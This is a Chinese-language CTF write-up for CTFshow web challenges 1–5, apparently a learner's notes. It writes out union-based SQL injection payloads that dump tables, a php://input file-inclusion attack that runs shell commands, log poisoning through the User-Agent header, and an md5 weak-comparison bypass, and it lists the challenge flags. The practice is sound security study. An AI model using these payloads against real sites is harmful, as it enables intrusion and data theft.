# CTFshow Web 1-5 题 Writeup
## 题目 1: web 签到题
- **考点**: 信息泄露
- **解题步骤**：
1. ctrl + u 
2. 找到`Y3Rmc2hvd3syMGEwMTdiZi0zYWUxLTRkYjAtYWU2MS05ZjM2M2VlMmM3ZDN9`
3. base64解码->flag
- **Flag**:`ctfshow{20a017bf-3ae1-4db0-ae61-9f363ee2c7d3}`

## 题目 2: web 2
- **考点**：SQL注入(union select)
- **解题步骤**:
1. 找显示点`'union select 1,2,3#`
2. '2'处显示->查数据库`' union select 1,database(),3#`
3. 得到'web2'->查表`' union select 1,group_concat(table_name),3 from information_schema.tables where table_schema = database() #`
4. 得到flag,user->查列`' union select 1,group_concat(column_name),3 from information_schema.columns where table_name = 'flag' #`
5. 得到flag->查值`' union select 1,group_concat(flag),3 from flag#`
- **Flag**:`ctfshow{521d4cf1-4d2f-40b6-b476-b5f3156a807b}`

## 题目 3: web 3
- **考点**: php 文件包含漏洞, php://input伪协议,RCE(远程代码执行)
- **解题步骤**:
1. 页面显示`<?php include($_GET['url']); ?>`,存在文件包含漏洞。
2. 利用`php://input`伪协议执行系统命令。
3. 使用burpsuite抓包，GET改为POST加上请求头`Content-Type: application/x-www-form-urlencoded`
4. body中输入`<?php system('ls'); ?>`,回显当前目录文件：`index.php ctf_go_go_go`
5. 读取文件`<?php system('cat ctf_go_go_go') ?>`,得到flag
- **FLag**:`ctfshow{ee93c76c-cf4f-47c0-933a-a63e32e4b8fd}`
- 说明：
1. `php://input`使得服务器直接读取post中的内容；
2. `include`使得代码被执行;
3. 漏洞的产生是如此

## 题目 4： web 4
- **考点**:php文件包含漏洞，伪协议过滤绕过
- **try**： 
1. 尝试`php:// data://`报错
2.  使用burp suite改useragent为`<?php system('ls'); ?>`
3.  成功`url=/var/log/nginx/access.log`读取日志
4. 但无法解题
- 说明：
1. 基本学会了日志读法
2. 但对问题的解决方案还需提升
## 题目 5: web 5
- **考点**:php弱类型比较
- **解题步骤**：
1. 审计代码，v1,v2GET传入；v1为纯字母，v2为纯数字，同时md5值弱相等
2. 传入`v1=QNKCDZO&v2=240610708`
5. 得到flag
- **Flag**：`ctfshow{daaaa1fb-78f9-4f70-b0b3-b0647ea7f767}`

## 总结：
1. 基本完成（web 4除外）
2. 需加强对SQL注入学习
3. 需掌握php伪协议
4. 学习日志注入
